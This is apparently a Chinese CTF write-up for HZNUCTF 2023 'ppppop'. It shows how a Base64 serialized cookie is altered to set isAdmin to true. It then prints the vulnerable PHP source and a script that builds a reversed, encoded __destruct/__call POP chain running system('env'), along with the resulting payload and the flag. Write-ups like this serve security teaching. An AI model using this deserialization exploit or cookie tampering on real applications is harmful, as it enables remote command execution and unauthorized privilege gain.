---
title: "[HZNUCTF 2023 preliminary] ppppop：Cookie 反序列化改 isAdmin + strrev + __destruct/__call POP 链读环境变量"
date: 2026-12-19 09:40:00 +0800
categories: [CTF竞赛]
tags: [CTF, HZNUCTF, PHP反序列化, POP链, strrev, __destruct, __call, Cookie, WP]
---

{% raw %}
HZNUCTF 2023 preliminary 的 ppppop，一条「Cookie 改权限 → 反序列化 POP 链」的完整链，附 7 张实操截图。抓包在 Cookie 里发现 Base64 编码的序列化串 O:4:"User":1:{s:7:"isAdmin";b:0;}，把 b:0 改成 b:1 重新序列化并 Base64 编码后发回去，通过 checkUser() 拿到 index.php 源码。源码里 POST 的 payload 要先 strrev(base64_decode($_POST['payload'])) 再 unserialize；类 A 的 __destruct() 用 new $this->className 建对象，再调用 $class->$funcName($this->args)，类 B 的 __call($func, $arg) 直接 $func($arg[0])。于是令 $a->className="B"、$a->funcName="system"、$a->args="env"，把 serialize($a) 先 strrev 再 Base64 编码得到 fTsidm5lIjozOnM7InNncmEiOjQ6czsibWV0c3lzIjo2OnM7ImVtYU5jbnVmIjo4OnM7IkIiOjE6czsiZW1hTnNzYWxjIjo5OnN7OjM6IkEiOjE6Tw==，POST 过去执行 system('env')，从环境变量里读出 flag NSSCTF{ca461ce7-45ca-41ed-bb9a-db095c21d1a5}。笔记含完整 EXP 生成脚本和每步截图。

## [HZNUCTF 2023 preliminary]ppppop
![image-20261219091518-4y7he50](https://toxic1-sudo.github.io/assets/posts/hznuctf2023-ppppop-cookie-unserialize-strrev-pop/image-20261219091518-4y7he50.png)
打开是空白
![image-20261219091745-w296ov8](https://toxic1-sudo.github.io/assets/posts/hznuctf2023-ppppop-cookie-unserialize-strrev-pop/image-20261219091745-w296ov8.png)
也没有发现什么
![image-20261219092010-n4blxkr](https://toxic1-sudo.github.io/assets/posts/hznuctf2023-ppppop-cookie-unserialize-strrev-pop/image-20261219092010-n4blxkr.png)
抓包找到序列化的一串base64编码
```
O:4:"User":1:{s:7:"isAdmin";b:0;}
```
其中 `isAdmin` 属性的值为 `false`
![image-20261219092221-fhm0fc8](https://toxic1-sudo.github.io/assets/posts/hznuctf2023-ppppop-cookie-unserialize-strrev-pop/image-20261219092221-fhm0fc8.png)
尝试将 `b:0` 修改为 `b:1`，重新序列化并进行 Base64 编码，将修改后的内容作为 Cookie 发送，成功获得后续页面
```
 <?php
error_reporting(0);
include('utils.php');

class A {
    public $className;
    public $funcName;
    public $args;

    public function __destruct() {
        $class = new $this->className;
        $funcName = $this->funcName;
        $class->$funcName($this->args);
    }
}

class B {
    public function __call($func, $arg) {
        $func($arg[0]);
    }
}

if(checkUser()) {
    highlight_file(__FILE__);
    $payload = strrev(base64_decode($_POST['payload']));
    unserialize($payload);
}
```
`__destruct()` 控制调用参数，`__call()` 实现动态函数调用
`strrev`--反转字符串
```
 <?php
error_reporting(0);
include('utils.php');

class A {
    public $className;
    public $funcName;
    public $args;
}

class B {

}
$a = new A();
$a -> className = "B";
$a -> funcName = "system";
$a -> args = "env";
echo base64_encode(strrev(serialize($a)));
```
```
fTsidm5lIjozOnM7InNncmEiOjQ6czsibWV0c3lzIjo2OnM7ImVtYU5jbnVmIjo4OnM7IkIiOjE6czsiZW1hTnNzYWxjIjo5OnN7OjM6IkEiOjE6Tw==
```
![image-20261219093614-qdb42ag](https://toxic1-sudo.github.io/assets/posts/hznuctf2023-ppppop-cookie-unserialize-strrev-pop/image-20261219093614-qdb42ag.png)
![image-20261219093717-49q7emt](https://toxic1-sudo.github.io/assets/posts/hznuctf2023-ppppop-cookie-unserialize-strrev-pop/image-20261219093717-49q7emt.png)
![image-20261219093810-w2r7b30](https://toxic1-sudo.github.io/assets/posts/hznuctf2023-ppppop-cookie-unserialize-strrev-pop/image-20261219093810-w2r7b30.png)
得到flag
```
NSSCTF{ca461ce7-45ca-41ed-bb9a-db095c21d1a5}
```
{% endraw %}
